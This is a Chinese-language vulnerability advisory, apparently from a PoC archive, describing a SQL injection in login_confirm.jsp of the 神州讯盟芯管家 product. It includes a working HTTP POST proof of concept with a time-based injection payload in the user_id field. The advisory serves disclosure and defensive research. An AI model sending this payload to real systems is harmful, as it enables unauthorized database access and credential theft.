---
title: 神州讯盟芯管家 login_confirm.jsp 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 神州讯盟芯管家
published: '2025-04-17'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9089.html
biupoc_url: https://poc.biu.life/ti/2v7PVeK05EgWgZK6QRwavtIKbTnaK-LDZhJF4aXQhHp9TL0kHlIkVH8h11geGMldug017s8dsgH65Ys30Z4RyOwX2_myzOWPmgaeK4EXh6IiSBmGjJL_Fg
references:
- https://www.ddpoc.com/DVB-2025-9089.html
- https://www.gm7.org/archives/32778
---

# 神州讯盟芯管家 login_confirm.jsp 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2v7PVeK05EgWgZK6QRwavtIKbTnaK-LDZhJF4aXQhHp9TL0kHlIkVH8h11geGMldug017s8dsgH65Ys30Z4RyOwX2_myzOWPmgaeK4EXh6IiSBmGjJL_Fg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：神州讯盟芯管家
- **收录日期**：2025-04-17
- **PoC 状态**：Public

## 描述

神州讯盟芯管家 login_confirm.jsp文件存在SQL注入漏洞，攻击者可通过构造恶意输入（如特殊字符或SQL语句）绕过身份验证，直接访问数据库，可能导致敏感信息泄露（如用户账号、密码）、数据篡改或服务器被控制。该漏洞源于未对用户提交的参数（如用户名、密码字段）进行严格的过滤或预编译处理，建议尽快修复，采用参数化查询或ORM框架以增强安全性。

## PoC

```http
POST /login_confirm.jsp HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

user_id=1%27;WAITFOR+DELAY+%270:0:5%27--&sn=8&macadress=&wm_types=%C4%A3%CC%AC%B4%B0%BF%DA&url=%2FSunmoIC%2F698D51A19D8A121CE581499D7B701668.jsp&url2=%2FSunmoIC%2F698D51A19D8A121CE581499D7B701668.jsp&password=admin&version=%D6%D0%CE%C4
```

独立文件：[`pocs/2025/2025_神州讯盟芯管家-login-confirm-jsp-存在sql注入漏洞.http`](../../pocs/2025/2025_神州讯盟芯管家-login-confirm-jsp-存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-9089.html
- https://www.gm7.org/archives/32778
